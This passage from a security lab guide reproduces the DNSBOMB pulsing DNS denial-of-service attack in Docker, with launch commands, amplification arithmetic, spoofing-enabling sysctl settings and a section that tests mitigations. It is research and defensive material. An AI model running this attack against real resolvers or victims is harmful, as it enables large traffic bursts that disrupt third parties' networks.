docker exec dnsbomb-attacker dig @172.30.0.3 google.com A +short

# Check Unbound is running on reflector
docker exec dnsbomb-reflector unbound-control status
```

### Step 4 — Open monitoring terminal on target

Open a **second terminal** and run:

```bash
# Live tcpdump — shows packets arriving at victim
docker exec -it dnsbomb-target \
    tcpdump -i eth0 -n udp port 53 \
    -l --immediate-mode \
    -q 2>&1 | awk '{print $1, $NF}'
```

For bandwidth visualisation, optionally run:

```bash
# Count bytes per second arriving on UDP/53
docker exec -it dnsbomb-target \
    tcpdump -i eth0 -n udp port 53 \
    -l --immediate-mode 2>/dev/null | \
    while read line; do
        echo "$line"
    done
```

### Step 5 — Watch reflector logs (third terminal)

```bash
# See Unbound's query aggregation behaviour in real time
docker logs -f dnsbomb-reflector
```

Look for:
- Many client queries logged
- Only **one** upstream query forwarded to `127.0.0.1:5353`
- All responses returned simultaneously after the hold period

### Step 6 — Launch the attack

```bash
docker exec -it dnsbomb-attacker python3 /usr/local/bin/dnsbomb.py \
    --queries 300 \
    --rate 30 \
    --edns0 4096 \
    --rounds 2
```

**What to observe:**
1. During `Ka-me`: Reflector logs show a stream of queries; attacker bandwidth is low (~few Kb/s)
2. During `Ha-me`: Reflector logs show only 1–5 upstream queries to `127.0.0.1:5353`
3. During `HA!!!`: Target tcpdump shows a sudden burst of UDP packets all arriving within ~50ms

---

## 12. Monitoring & Verification

### Reading the tcpdump output

A **pre-burst** baseline on the target looks like:
```
(silence — no UDP/53 traffic arriving at victim)
```

During the **pulse burst**, the target will see:
```
HH:MM:SS.001  IP 172.30.0.3.53 > 172.30.0.4.XXXXX: UDP, length 4096
HH:MM:SS.001  IP 172.30.0.3.53 > 172.30.0.4.XXXXX: UDP, length 4096
HH:MM:SS.002  IP 172.30.0.3.53 > 172.30.0.4.XXXXX: UDP, length 4096
HH:MM:SS.002  IP 172.30.0.3.53 > 172.30.0.4.XXXXX: UDP, length 4096
... (N lines within ~50ms window) ...
```

### Capturing a PCAP for analysis

```bash
# On target — capture the burst for offline analysis
docker exec dnsbomb-target \
    tcpdump -i eth0 -n udp port 53 -w /tmp/dnsbomb-burst.pcap -c 5000

# Copy to host for Wireshark analysis
docker cp dnsbomb-target:/tmp/dnsbomb-burst.pcap ./dnsbomb-burst.pcap
wireshark dnsbomb-burst.pcap
```

In Wireshark, apply the display filter:
```
ip.src == 172.30.0.3 && udp.dstport != 53
```

Use **Statistics → I/O Graph** with a 10ms interval to visualise the pulse spike.

### Checking query aggregation worked

```bash
# Inspect reflector logs for aggregation evidence
docker logs dnsbomb-reflector 2>&1 | grep -E "query|reply|ACCUMULATE|CONCENTRATE"
```

You should see **many more** `query from 172.30.0.4` entries (from Unbound's perspective — these are the spoofed client queries) than `query from 127.0.0.1` entries (the single aggregated upstream query).

---

## 13. Amplification Factor Explained

### Formula (from Section 4.4 of the paper)

```
BAF = PCE × SCE × TCE

Where:
  PCE = PV / PA    = (# responses to victim) / (# queries from attacker)
      ≈ 1.0        (each query yields one response, aggregation is on NS side)

  SCE = SV / SA    = (response packet size) / (query packet size)
      ≈ 4096 / 80  ≈ 51x   (EDNS0 size / avg query size)

  TCE = TA / TV    = (accumulation time) / (burst window duration)
      ≈ 10s / 0.05s = 200x  (10s timeout / 50ms fast-returning window)

  BAF ≈ 1.0 × 51 × 200 = 10,200x  (theoretical for this lab config)
```

### Lab-scale interpretation

| Metric | Attacker Side | Victim Side |
|--------|--------------|-------------|
| Traffic rate | ~30 QPS × 80B = ~19 Kb/s | ~300 × 4096B in 50ms = ~196 Mb/s burst |
| Duration | 10 seconds (accumulation) | ~50 milliseconds (burst) |
| BAF | — | ~10,200× |
| Nameserver load | 1–5 queries total | — |

> **Note:** The paper's real-world tests achieved **21,881x BAF** with Unbound and **2.9 Gb/s** peak pulse magnitude. This lab will achieve a fraction of that due to Docker networking overhead and reduced query counts, but the mechanism is identical.

### Dry-run metric calculator

```bash
# Calculate theoretical metrics without sending any packets
docker exec dnsbomb-attacker python3 /usr/local/bin/dnsbomb.py \
    --queries 500 \
    --edns0 4096 \
    --dry-run
```

---

## 14. Mitigation Validation

After observing the attack, apply the mitigations from Section 7.2 of the paper one-by-one and re-run the attack to observe BAF reduction.

### Mitigation 1 — Reduce resolver timeout (RFC 8767 recommendation: 1.8s)

Edit `reflector/unbound.conf`:
```conf
# Change:
resolver-query-timeout: 10000
# To:
resolver-query-timeout: 1800   # 1.8 seconds
```

Rebuild and re-run:
```bash
docker compose build reflector && docker compose up -d reflector
docker exec -it dnsbomb-attacker python3 /usr/local/bin/dnsbomb.py --queries 300 --rate 30
```

**Expected effect:** TCE drops from 200x to ~36x → BAF drops ~82%.

### Mitigation 2 — Restrict EDNS0 packet size (DNS Flag Day 2020: 1232B)

Edit `reflector/unbound.conf`:
```conf
# Change:
edns-buffer-size: 4096
# To:
edns-buffer-size: 1232
```

**Expected effect:** SCE drops from ~51x to ~15x → BAF drops ~70%.

### Mitigation 3 — Restrict rate-limit

```conf
# Change:
ip-ratelimit: 5000
# To:
ip-ratelimit: 100
```

**Expected effect:** Fewer accumulated queries → lower pulse magnitude.

### Mitigation 4 — Extend response-returning time (most effective per paper)

In `reflector/nameserver_delay.py`, reduce the hold time so the nameserver responds quickly — this means Unbound's response fast-returning is staggered rather than simultaneous:

The equivalent in a production resolver is a **slow-return policy** where responses are spaced out over time rather than sent all at once. Paper Table 8 shows this reduces Unbound's BAF from **21,881x → 20x** (0.1% remaining).

### Mitigation results summary (from paper, Table 8)

| Mitigation Applied | Unbound BAF Remaining |
|-------------------|----------------------|
| Baseline (no mitigation) | 21,881x (100%) |
| Timeout → 1s | 2,399x (11%) |
| Rate-limit → 100 | 4,526x (21%) |
| EDNS0 → 1232B | 4,401x (20%) |
| Response time = timeout | 45x (0.2%) |
| **All restrictions** | **20x (0.1%)** |

---

## 15. Teardown

```bash
# Stop and remove all containers
docker compose down

# Remove images (optional)
docker compose down --rmi all

# Remove the lab directory entirely
cd ..
rm -rf dnsbomb-lab/
```

---

## Appendix A — Troubleshooting

| Issue | Likely cause | Fix |
|-------|-------------|-----|
| `Operation not permitted` in attacker | Missing `CAP_NET_RAW` | Ensure `cap_add: [NET_RAW]` in compose |
| No packets at target | Spoofed packets dropped by Docker | Run `sysctl -w net.ipv4.conf.all.rp_filter=0` on host |
| Unbound fails to start | Config syntax error | Run `unbound-checkconf /etc/unbound/unbound.conf` |
| Empty response from nameserver | Hold time > Unbound timeout | Reduce `HOLD_SECONDS` in `nameserver_delay.py` |
| No query aggregation visible | Domain hitting cache | Ensure subdomain randomisation is working |

### Enabling IP spoofing on the Docker host (if needed)

Docker may drop packets with spoofed source IPs due to reverse path filtering. Run on the **host** machine:

```bash
sudo sysctl -w net.ipv4.conf.all.rp_filter=0
sudo sysctl -w net.ipv4.conf.default.rp_filter=0
sudo sysctl -w net.ipv4.conf.docker0.rp_filter=0
```

---

## Appendix B — References

- Li, X. et al. (2024). *DNSBOMB: A New Practical-and-Powerful Pulsing DoS Attack Exploiting DNS Queries-and-Responses.* IEEE S&P 2024.
- CVE-2024-25617 — Unbound DNS resolver
- RFC 8767 — Serving Stale Data to Improve DNS Resiliency
- RFC 6891 — Extension Mechanisms for DNS (EDNS0)
- DNS Flag Day 2020 — https://www.dnsflagday.net/2020/
- Unbound Configuration Reference — https://unbound.docs.nlnetlabs.nl/

---

*Generated for authorized security research. Confine all testing to the isolated 172.30.0.0/24 Docker bridge network.*
